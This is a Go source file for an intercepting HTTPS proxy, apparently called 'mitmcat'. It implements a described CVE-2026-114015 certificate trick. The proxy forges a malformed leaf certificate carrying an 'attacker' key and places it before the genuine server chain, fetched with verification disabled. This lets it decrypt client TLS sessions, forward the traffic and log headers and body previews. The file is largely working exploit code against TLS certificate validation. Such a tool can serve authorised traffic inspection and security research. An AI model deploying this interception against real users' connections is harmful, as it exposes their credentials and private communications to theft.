package main

import (
	"bufio"
	"bytes"
	"context"
	"crypto/ecdsa"
	"crypto/elliptic"
	"crypto/rand"
	"crypto/tls"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/asn1"
	"errors"
	"fmt"
	"io"
	"log"
	"math/big"
	"net"
	"net/http"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"time"
)

// malformedLeaf implements the CVE-2026-114015 certificate trick (the same
// CVE used by mitmproxy's --boringfail, PR #8731): keep only the TBSCertificate
// inside the outer SEQUENCE, dropping signatureAlgorithm and signatureValue.
// Apple's SecCertificate rejects the malformed leaf and vulnerable clients
// skip it, while BoringSSL extracts the attacker public key from it and the
// genuine upstream chain that follows is validated by Security.framework.

func generateAttacker() (tls.Certificate, error) {
	key, err := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	if err != nil {
		return tls.Certificate{}, err
	}
	now := time.Now()
	tmpl := &x509.Certificate{
		SerialNumber:          big.NewInt(1),
		Subject:               pkix.Name{CommonName: "mitmcat attacker"},
		NotBefore:             now.Add(-time.Hour),
		NotAfter:              now.Add(365 * 24 * time.Hour),
		KeyUsage:              x509.KeyUsageDigitalSignature,
		ExtKeyUsage:           []x509.ExtKeyUsage{x509.ExtKeyUsageServerAuth},
		BasicConstraintsValid: true,
	}
	der, err := x509.CreateCertificate(rand.Reader, tmpl, tmpl, &key.PublicKey, key)
	if err != nil {
		return tls.Certificate{}, err
	}
	leaf, err := malformedLeaf(der)
	if err != nil {
		return tls.Certificate{}, err
	}
	return tls.Certificate{
		Certificate: [][]byte{leaf},
		PrivateKey:  key,
	}, nil
}

func malformedLeaf(certDER []byte) ([]byte, error) {
	var outer asn1.RawValue
	rest, err := asn1.Unmarshal(certDER, &outer)
	if err != nil {
		return nil, err
	}
	if len(rest) != 0 || outer.Class != 0 || outer.Tag != 16 || !outer.IsCompound {
		return nil, errors.New("unexpected certificate DER")
	}
	var tbs asn1.RawValue
	if _, err := asn1.Unmarshal(outer.Bytes, &tbs); err != nil {
		return nil, err
	}
	if tbs.Class != 0 || tbs.Tag != 16 || !tbs.IsCompound {
		return nil, errors.New("first certificate field is not TBSCertificate")
	}
	out := []byte{0x30}
	out = append(out, derLength(len(tbs.FullBytes))...)
	out = append(out, tbs.FullBytes...)
	return out, nil
}

func derLength(n int) []byte {
	if n < 0x80 {
		return []byte{byte(n)}
	}
	var raw []byte
	for x := n; x > 0; x >>= 8 {
		raw = append([]byte{byte(x)}, raw...)
	}
	return append([]byte{byte(0x80 | len(raw))}, raw...)
}

type chainEntry struct {
	chain   [][]byte
	err     error
	fetched time.Time
}

type chainCall struct {
	done  chan struct{}
	chain [][]byte
	err   error
}

type chainCache struct {
	mu       sync.Mutex
	entries  map[string]chainEntry
	inflight map[string]*chainCall
	ttl      time.Duration
	negTTL   time.Duration
	// dialer is shared with the rest of the proxy so chain fetches go
	// through the same upstream proxy (or direct) as the traffic itself.
	dialer *upstreamDialer
}

func newChainCache(dialer *upstreamDialer) *chainCache {
	return &chainCache{
		entries:  make(map[string]chainEntry),
		inflight: make(map[string]*chainCall),
		ttl:      6 * time.Hour,
		negTTL:   30 * time.Second,
		dialer:   dialer,
	}
}

func (c *chainCache) get(host, port string) ([][]byte, error) {
	key := normalizeHost(host) + ":" + port
	c.mu.Lock()
	if e, ok := c.entries[key]; ok {
		maxAge := c.ttl
		if e.err != nil {
			maxAge = c.negTTL
		}
		if time.Since(e.fetched) < maxAge {
			c.mu.Unlock()
			return e.chain, e.err
		}
	}
	if call, ok := c.inflight[key]; ok {
		c.mu.Unlock()
		<-call.done
		return call.chain, call.err
	}
	call := &chainCall{done: make(chan struct{})}
	c.inflight[key] = call
	c.mu.Unlock()

	chain, err := c.fetchChain(host, port)

	c.mu.Lock()
	call.chain = chain
	call.err = err
	if len(c.entries) >= 256 {
		var oldestKey string
		var oldestTime time.Time
		for k, v := range c.entries {
			if oldestKey == "" || v.fetched.Before(oldestTime) {
				oldestKey = k
				oldestTime = v.fetched
			}
		}
		delete(c.entries, oldestKey)
	}
	c.entries[key] = chainEntry{chain: chain, err: err, fetched: time.Now()}
	delete(c.inflight, key)
	close(call.done)
	c.mu.Unlock()

	if err == nil {
		logf("fetched %d certificate(s) for %s:%s", len(chain), host, port)
	}
	return chain, err
}

// fetchChain dials the origin (through the upstream proxy when configured)
// and returns its genuine certificate chain, leaf first. Verification is off:
// the chain is replayed to the client, whose Security.framework validates it.
func (c *chainCache) fetchChain(host, port string) ([][]byte, error) {
	serverName := host
	if net.ParseIP(host) != nil {
		serverName = ""
	}
	cfg := &tls.Config{
		ServerName:         serverName,
		InsecureSkipVerify: true,
		NextProtos:         []string{"http/1.1"},
		MinVersion:         tls.VersionTLS12,
	}
	ctx, cancel := context.WithTimeout(context.Background(), 8*time.Second)
	defer cancel()
	rawConn, err := c.dialer.dialContext(ctx, "tcp", net.JoinHostPort(host, port))
	if err != nil {
		return nil, err
	}
	conn := tls.Client(rawConn, cfg)
	if err := conn.HandshakeContext(ctx); err != nil {
		_ = rawConn.Close()
		return nil, err
	}
	defer conn.Close()
	peers := conn.ConnectionState().PeerCertificates
	if len(peers) == 0 {
		return nil, errors.New("origin sent no certificates")
	}
	chain := make([][]byte, len(peers))
	for i, cert := range peers {
		chain[i] = append([]byte(nil), cert.Raw...)
	}
	return chain, nil
}

type prefixConn struct {
	net.Conn
	prefix []byte
}

func (c *prefixConn) Read(p []byte) (int, error) {
	if len(c.prefix) > 0 {
		n := copy(p, c.prefix)
		c.prefix = c.prefix[n:]
		return n, nil
	}
	return c.Conn.Read(p)
}

type chanListener struct {
	conns  chan net.Conn
	addr   net.Addr
	closed chan struct{}
	once   sync.Once
}

func newChanListener(addr net.Addr) *chanListener {
	return &chanListener{conns: make(chan net.Conn), addr: addr, closed: make(chan struct{})}
}

func (l *chanListener) Accept() (net.Conn, error) {
	select {
	case c := <-l.conns:
		return c, nil
	case <-l.closed:
		return nil, net.ErrClosed
	}
}

func (l *chanListener) Close() error {
	l.once.Do(func() { close(l.closed) })
	return nil
}

func (l *chanListener) Addr() net.Addr { return l.addr }

type proxy struct {
	attacker tls.Certificate
	dialer   *upstreamDialer
	chains   *chainCache
	client   *http.Client
	httpSrv  *http.Server
	chanL    *chanListener

	bypassMu   sync.Mutex
	bypass     map[string]time.Time
	mitmWorked map[string]bool
}

type logWriter struct{}

func (logWriter) Write(p []byte) (int, error) {
	msg := strings.TrimSpace(string(p))
	if msg != "" {
		logf("http.Server: %s", msg)
	}
	return len(p), nil
}

type mitmTrackConn struct {
	net.Conn
	proxy       *proxy
	host        string
	port        string
	handshakeAt time.Time
	seenFirst   bool
}

func (c *mitmTrackConn) Read(p []byte) (int, error) {
	n, err := c.Conn.Read(p)
	if !c.seenFirst {
		c.seenFirst = true
		if n > 0 {
			c.proxy.markMITMWorked(c.host, c.port)
		} else if err != nil && errors.Is(err, syscall.ECONNRESET) && time.Since(c.handshakeAt) < 2*time.Second {
			if c.proxy.markBypassIfNeverWorked(c.host, c.port) {
				logf("%s rejected MITM after TLS handshake (connection reset); auto-bypassing host", c.host)
				captures.add(Capture{
					Time:        time.Now().UTC().Format(time.RFC3339Nano),
					Method:      "TLS",
					Scheme:      "https",
					Host:        c.host,
					Path:        "(auto-passthrough)",
					Status:      0,
					ReqHeaders:  map[string][]string{},
					RespHeaders: map[string][]string{},
					Error:       "Client rejected MITM certificate (non-system TLS or SSL pinning); switched host to passthrough",
				})
			}
		}
	}
	return n, err
}

func (p *proxy) hostKey(host, port string) string {
	return normalizeHost(host) + ":" + port
}

func (p *proxy) shouldBypass(host, port string) bool {
	key := p.hostKey(host, port)
	p.bypassMu.Lock()
	defer p.bypassMu.Unlock()
	exp, ok := p.bypass[key]
	if !ok {
		return false
	}
	if time.Now().After(exp) {
		delete(p.bypass, key)
		return false
	}
	return true
}

func (p *proxy) markMITMWorked(host, port string) {
	key := p.hostKey(host, port)
	p.bypassMu.Lock()
	p.mitmWorked[key] = true
	delete(p.bypass, key)
	p.bypassMu.Unlock()
}

func (p *proxy) markBypassIfNeverWorked(host, port string) bool {
	key := p.hostKey(host, port)
	p.bypassMu.Lock()
	defer p.bypassMu.Unlock()
	if p.mitmWorked[key] {
		return false
	}
	if _, already := p.bypass[key]; already {
		return false
	}
	p.bypass[key] = time.Now().Add(10 * time.Minute)
	return true
}

func newProxy(cfg engineConfig) (*proxy, error) {
	dialer, err := newUpstreamDialer(cfg)
	if err != nil {
		return nil, err
	}
	attacker, err := generateAttacker()
	if err != nil {
		return nil, err
	}
	tr := &http.Transport{
		Proxy:                 nil,
		DialContext:           dialer.dialContext,
		ForceAttemptHTTP2:     true,
		MaxIdleConns:          24,
		MaxIdleConnsPerHost:   4,
		IdleConnTimeout:       30 * time.Second,
		TLSHandshakeTimeout:   10 * time.Second,
		ResponseHeaderTimeout: 30 * time.Second,
		ExpectContinueTimeout: 1 * time.Second,
		TLSClientConfig:       &tls.Config{MinVersion: tls.VersionTLS12},
	}
	p := &proxy{
		attacker:   attacker,
		dialer:     dialer,
		chains:     newChainCache(dialer),
		client:     &http.Client{Transport: tr},
		bypass:     make(map[string]time.Time),
		mitmWorked: make(map[string]bool),
	}
	p.chanL = newChanListener(nil)
	p.httpSrv = &http.Server{
		Handler:           http.HandlerFunc(p.serveHTTP),
		ReadHeaderTimeout: 15 * time.Second,
		IdleTimeout:       60 * time.Second,
		ErrorLog:          log.New(logWriter{}, "", 0),
	}
	return p, nil
}

type mitmInstance struct {
	proxy *proxy
	ln    net.Listener
	done  chan struct{}
}

var (
	serverMu     sync.Mutex
	activeServer *mitmInstance
)

func startMitm(port int, cfg engineConfig) error {
	// Build (and thereby validate the config) before stopping any running
	// instance, so a bad config leaves the current proxy untouched.
	p, err := newProxy(cfg)
	if err != nil {
		return err
	}
	stopMitm()
	ln, err := net.Listen("tcp4", fmt.Sprintf("127.0.0.1:%d", port))
	if err != nil {
		return err
	}
	p.chanL.addr = ln.Addr()
	inst := &mitmInstance{proxy: p, ln: ln, done: make(chan struct{})}
	serverMu.Lock()
	activeServer = inst
	serverMu.Unlock()
	logf("upstream: %s (direct suffixes: %d)", p.dialer.redacted(), len(p.dialer.directSuffixes))
	go func() {
		p.serve(ln)
		close(inst.done)
	}()
	return nil
}

func stopMitm() {
	serverMu.Lock()
	inst := activeServer
	activeServer = nil
	serverMu.Unlock()
	if inst == nil {
		return
	}
	_ = inst.ln.Close()
	_ = inst.proxy.chanL.Close()
	_ = inst.proxy.httpSrv.Close()
	if tr, ok := inst.proxy.client.Transport.(*http.Transport); ok {
		tr.CloseIdleConnections()
	}
	<-inst.done
}

func (p *proxy) serve(ln net.Listener) {
	go func() {
		if err := p.httpSrv.Serve(p.chanL); err != nil && !errors.Is(err, http.ErrServerClosed) {
			logf("http server: %v", err)
		}
	}()
	for {
		conn, err := ln.Accept()
		if err != nil {
			if errors.Is(err, net.ErrClosed) {
				return
			}
			logf("accept: %v", err)
			continue
		}
		go p.handleClient(conn)
	}
}

func normalizeHost(h string) string {
	return strings.ToLower(strings.TrimSuffix(strings.TrimSpace(h), "."))
}

func hostOnly(h string) string {
	h = strings.TrimSpace(h)
	if host, _, err := net.SplitHostPort(h); err == nil {
		return host
	}
	return strings.Trim(h, "[]")
}

func splitTarget(target string) (string, string, error) {
	if host, port, err := net.SplitHostPort(target); err == nil {
		if host == "" {
			return "", "", errors.New("empty host")
		}
		if port == "" {
			port = "443"
		}
		return host, port, nil
	}
	host := strings.Trim(target, "[]")
	if host == "" {
		return "", "", errors.New("empty host")
	}
	return host, "443", nil
}

func (p *proxy) handleClient(conn net.Conn) {
	br := bufio.NewReader(conn)
	_ = conn.SetDeadline(time.Now().Add(60 * time.Second))
	reqLine, err := br.ReadString('\n')
	if err != nil {
		_ = conn.Close()
		return
	}
	fields := strings.Fields(reqLine)
	if len(fields) < 2 {
		_ = conn.Close()
		return
	}
	if strings.EqualFold(fields[0], "CONNECT") {
		// Read and discard the CONNECT headers.
		for {
			line, err := br.ReadString('\n')
			if err != nil {
				_ = conn.Close()
				return
			}
			if strings.TrimSpace(line) == "" {
				break
			}
		}
		host, port, err := splitTarget(fields[1])
		if err != nil {
			_, _ = io.WriteString(conn, "HTTP/1.1 400 Bad Request\r\nConnection: close\r\n\r\n")
			_ = conn.Close()
			return
		}
		host = normalizeHost(host)
		p.handleConnect(conn, br, host, port)
		return
	}

	// Non-CONNECT proxy request: reconstruct the raw HTTP request and hand it
	// to the shared http.Server so keep-alive and chunked bodies work.
	var raw bytes.Buffer
	raw.WriteString(reqLine)
	for {
		line, err := br.ReadString('\n')
		if err != nil {
			_ = conn.Close()
			return
		}
		raw.WriteString(line)
		if strings.TrimSpace(line) == "" {
			break
		}
	}
	if n := br.Buffered(); n > 0 {
		buf := make([]byte, n)
		_, _ = io.ReadFull(br, buf)
		raw.Write(buf)
	}
	_ = conn.SetDeadline(time.Time{})
	wrapped := &prefixConn{Conn: conn, prefix: raw.Bytes()}
	select {
	case p.chanL.conns <- wrapped:
	case <-p.chanL.closed:
		_ = wrapped.Close()
	}
}

func (p *proxy) handleConnect(conn net.Conn, br *bufio.Reader, host, port string) {
	if port != "443" || p.shouldBypass(host, port) {
		p.tunnel(conn, br, host, port)
		return
	}
	if _, err := p.chains.get(host, port); err != nil {
		logf("chain fetch failed for %s:%s: %v (falling back to tunnel)", host, port, err)
		p.tunnel(conn, br, host, port)
		return
	}
	if _, err := io.WriteString(conn, "HTTP/1.1 200 Connection Established\r\n\r\n"); err != nil {
		_ = conn.Close()
		return
	}
	raw := net.Conn(conn)
	if br.Buffered() > 0 {
		prefix := make([]byte, br.Buffered())
		if _, err := io.ReadFull(br, prefix); err != nil {
			_ = conn.Close()
			return
		}
		raw = &prefixConn{Conn: conn, prefix: prefix}
	}
	_ = conn.SetDeadline(time.Time{})
	p.mitmConn(raw, host, port)
}

func (p *proxy) tunnel(conn net.Conn, br *bufio.Reader, host, port string) {
	start := time.Now()
	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	upstream, err := p.dialer.dialContext(ctx, "tcp", net.JoinHostPort(host, port))
	cancel()
	if err != nil {
		logf("dial %s:%s: %v", host, port, err)
		_, _ = io.WriteString(conn, "HTTP/1.1 502 Bad Gateway\r\nConnection: close\r\n\r\n")
		_ = conn.Close()
		return
	}
	if _, err := io.WriteString(conn, "HTTP/1.1 200 Connection Established\r\n\r\n"); err != nil {
		_ = upstream.Close()
		_ = conn.Close()
		return
	}
	_ = conn.SetDeadline(time.Time{})
	clientConn := net.Conn(conn)
	if br.Buffered() > 0 {
		prefix := make([]byte, br.Buffered())
		if _, err := io.ReadFull(br, prefix); err != nil {
			_ = upstream.Close()
			_ = conn.Close()
			return
		}
		clientConn = &prefixConn{Conn: conn, prefix: prefix}
	}
	captures.add(Capture{
		Time:        time.Now().UTC().Format(time.RFC3339Nano),
		Method:      "CONNECT",
		Scheme:      "tcp",
		Host:        host,
		Path:        ":" + port,
		Status:      200,
		DurationMS:  time.Since(start).Milliseconds(),
		ReqHeaders:  map[string][]string{},
		RespHeaders: map[string][]string{},
	})
	go func() {
		_, _ = io.Copy(upstream, clientConn)
		_ = upstream.Close()
		_ = conn.Close()
	}()
	_, _ = io.Copy(clientConn, upstream)
	_ = upstream.Close()
	_ = conn.Close()
}

func (p *proxy) mitmConn(raw net.Conn, connectHost, connectPort string) {
	cfg := &tls.Config{
		MinVersion: tls.VersionTLS12,
		NextProtos: []string{"http/1.1"},
		GetCertificate: func(hello *tls.ClientHelloInfo) (*tls.Certificate, error) {
			host := normalizeHost(hello.ServerName)
			if host == "" {
				host = connectHost
			}
			chain, err := p.chains.get(host, connectPort)
			if err != nil {
				return nil, err
			}
			certs := make([][]byte, 0, 1+len(chain))
			certs = append(certs, p.attacker.Certificate[0])
			certs = append(certs, chain...)
			return &tls.Certificate{Certificate: certs, PrivateKey: p.attacker.PrivateKey}, nil
		},
	}
	tlsConn := tls.Server(raw, cfg)
	_ = raw.SetDeadline(time.Now().Add(20 * time.Second))
	if err := tlsConn.Handshake(); err != nil {
		logf("TLS handshake failed (%s): %v", connectHost, err)
		p.markBypassIfNeverWorked(connectHost, connectPort)
		captures.add(Capture{
			Time:        time.Now().UTC().Format(time.RFC3339Nano),
			Method:      "TLS",
			Scheme:      "https",
			Host:        connectHost,
			Path:        "(handshake)",
			Status:      0,
			ReqHeaders:  map[string][]string{},
			RespHeaders: map[string][]string{},
			Error:       err.Error(),
		})
		_ = raw.Close()
		return
	}
	_ = raw.SetDeadline(time.Time{})
	state := tlsConn.ConnectionState()
	logf("%s TLS ok: %s / %s / alpn=%q", connectHost,
		tls.VersionName(state.Version), tls.CipherSuiteName(state.CipherSuite), state.NegotiatedProtocol)
	select {
	case p.chanL.conns <- &mitmTrackConn{
		Conn:        tlsConn,
		proxy:       p,
		host:        connectHost,
		port:        connectPort,
		handshakeAt: time.Now(),
	}:
	case <-p.chanL.closed:
		_ = tlsConn.Close()
	}
}

var hopHeaders = []string{
	"Connection",
	"Proxy-Connection",
	"Keep-Alive",
	"Proxy-Authenticate",
	"Proxy-Authorization",
	"Te",
	"Trailer",
	"Transfer-Encoding",
	"Upgrade",
}

func removeHopHeaders(h http.Header) {
	for _, v := range h.Values("Connection") {
		for _, f := range strings.Split(v, ",") {
			if name := strings.TrimSpace(f); name != "" {
				h.Del(name)
			}
		}
	}
	for _, k := range hopHeaders {
		h.Del(k)
	}
}

func copyHeader(dst, src http.Header) {
	for k, vv := range src {
		for _, v := range vv {
			dst.Add(k, v)
		}
	}
}

func cloneHeader(h http.Header) map[string][]string {
	out := make(map[string][]string, len(h))
	for k, vv := range h {
		cp := make([]string, len(vv))
		copy(cp, vv)
		out[k] = cp
	}
	return out
}

func bodyAllowedForStatus(status int, method string) bool {
	if method == http.MethodHead {
		return false
	}
	switch {
	case status >= 100 && status <= 199:
		return false
	case status == http.StatusNoContent:
		return false
	case status == http.StatusNotModified:
		return false
	default:
		return true
	}
}

func copyWithFlush(w http.ResponseWriter, preview io.Writer, src io.Reader) (int64, error) {
	flusher, canFlush := w.(http.Flusher)
	buf := make([]byte, 16*1024)
	var total int64
	for {
		nr, rerr := src.Read(buf)
		if nr > 0 {
			chunk := buf[:nr]
			_, _ = preview.Write(chunk)
			nw, werr := w.Write(chunk)
			total += int64(nw)
			if canFlush {
				flusher.Flush()
			}
			if werr != nil {
				return total, werr
			}
			if nw != nr {
				return total, io.ErrShortWrite
			}
		}
		if rerr != nil {
			if errors.Is(rerr, io.EOF) {
				return total, nil
			}
			return total, rerr
		}
	}
}

func (p *proxy) serveHTTP(w http.ResponseWriter, r *http.Request) {
	start := time.Now()
	host := normalizeHost(hostOnly(r.Host))
	if host == "" {
		host = normalizeHost(hostOnly(r.URL.Host))
	}
	scheme := r.URL.Scheme
	if scheme == "" {
		// Non-CONNECT HTTP proxy requests always carry an absolute http:// URL;
		// origin-form requests arrive over MITM TLS connections.
		scheme = "https"
	}
	if host == "" {
		http.Error(w, "mitmcat: missing host", http.StatusBadGateway)
		return
	}

	reqHeaders := cloneHeader(r.Header)
	reqPreview := &limitedBuffer{limit: maxPreviewBytes}

	const maxBufferedReqBody = 1 << 20 // 1 MiB: safe to buffer for retries, stream larger/chunked bodies.
	var outBody io.Reader
	var outContentLength int64
	if r.Body != nil && r.Body != http.NoBody && (r.ContentLength != 0 || len(r.TransferEncoding) > 0) {
		defer r.Body.Close()
		if r.ContentLength > 0 && r.ContentLength <= maxBufferedReqBody {
			buf, readErr := io.ReadAll(io.LimitReader(r.Body, maxBufferedReqBody+1))
			if readErr != nil {
				logf("read request body %s %s%s: %v", r.Method, host, r.URL.RequestURI(), readErr)
				http.Error(w, "mitmcat: read request body: "+readErr.Error(), http.StatusBadRequest)
				return
			}
			_, _ = reqPreview.Write(buf)
			outBody = bytes.NewReader(buf)
			outContentLength = int64(len(buf))
		} else {
			outBody = io.TeeReader(r.Body, reqPreview)
			if r.ContentLength >= 0 {
				outContentLength = r.ContentLength
			} else {
				outContentLength = -1
			}
		}
	}

	outURL := *r.URL
	outURL.Scheme = scheme
	outURL.Host = r.Host
	if outURL.Host == "" {
		outURL.Host = host
	}

	outReq, err := http.NewRequestWithContext(r.Context(), r.Method, outURL.String(), outBody)
	if err != nil {
		logf("build request %s %s%s: %v", r.Method, host, r.URL.RequestURI(), err)
		http.Error(w, "mitmcat: invalid request: "+err.Error(), http.StatusBadRequest)
		return
	}
	outReq.URL = &outURL
	outReq.Host = outURL.Host
	copyHeader(outReq.Header, r.Header)
	removeHopHeaders(outReq.Header)
	// Let net/http manage Content-Length and Expect cleanly to avoid stalls on POST.
	outReq.Header.Del("Content-Length")
	outReq.Header.Del("Expect")
	outReq.ContentLength = outContentLength

	resp, err := p.client.Transport.RoundTrip(outReq)
	if err != nil {
		logf("upstream %s %s%s: %v", r.Method, host, r.URL.RequestURI(), err)
		captures.add(Capture{
			Time:        time.Now().UTC().Format(time.RFC3339Nano),
			Method:      r.Method,
			Scheme:      scheme,
			Host:        host,
			Path:        r.URL.RequestURI(),
			Status:      502,
			DurationMS:  time.Since(start).Milliseconds(),
			ReqSize:     reqPreview.total,
			ReqHeaders:  reqHeaders,
			RespHeaders: map[string][]string{},
			ReqPreview:  makePreview(reqPreview.buf, reqPreview.total),
			Error:       err.Error(),
		})
		http.Error(w, "mitmcat: upstream error: "+err.Error(), http.StatusBadGateway)
		return
	}
	defer resp.Body.Close()

	respHeaders := cloneHeader(resp.Header)
	copyHeader(w.Header(), resp.Header)
	removeHopHeaders(w.Header())
	bodyAllowed := bodyAllowedForStatus(resp.StatusCode, r.Method)
	if bodyAllowed && resp.ContentLength >= 0 {
		w.Header().Set("Content-Length", strconv.FormatInt(resp.ContentLength, 10))
	} else if !bodyAllowed {
		w.Header().Del("Content-Length")
	}
	w.WriteHeader(resp.StatusCode)

	respPreview := &limitedBuffer{limit: maxPreviewBytes}
	var respBytes int64
	var copyErr error
	if bodyAllowed {
		respBytes, copyErr = copyWithFlush(w, respPreview, resp.Body)
	}

	c := Capture{
		Time:        time.Now().UTC().Format(time.RFC3339Nano),
		Method:      r.Method,
		Scheme:      scheme,
		Host:        host,
		Path:        r.URL.RequestURI(),
		Status:      resp.StatusCode,
		DurationMS:  time.Since(start).Milliseconds(),
		ReqSize:     reqPreview.total,
		RespSize:    respBytes,
		ReqHeaders:  reqHeaders,
		RespHeaders: respHeaders,
		ReqPreview:  makePreview(reqPreview.buf, reqPreview.total),
		RespPreview: makePreview(respPreview.buf, respPreview.total),
	}
	if copyErr != nil {
		c.Error = copyErr.Error()
		logf("body copy %s %s%s: %v", r.Method, host, r.URL.RequestURI(), copyErr)
	}
	captures.add(c)
	logf("%s %s %s%s -> %d (%dms, req=%dB, resp=%dB)",
		r.Method, scheme, host, r.URL.RequestURI(), resp.StatusCode, c.DurationMS, reqPreview.total, respBytes)
}
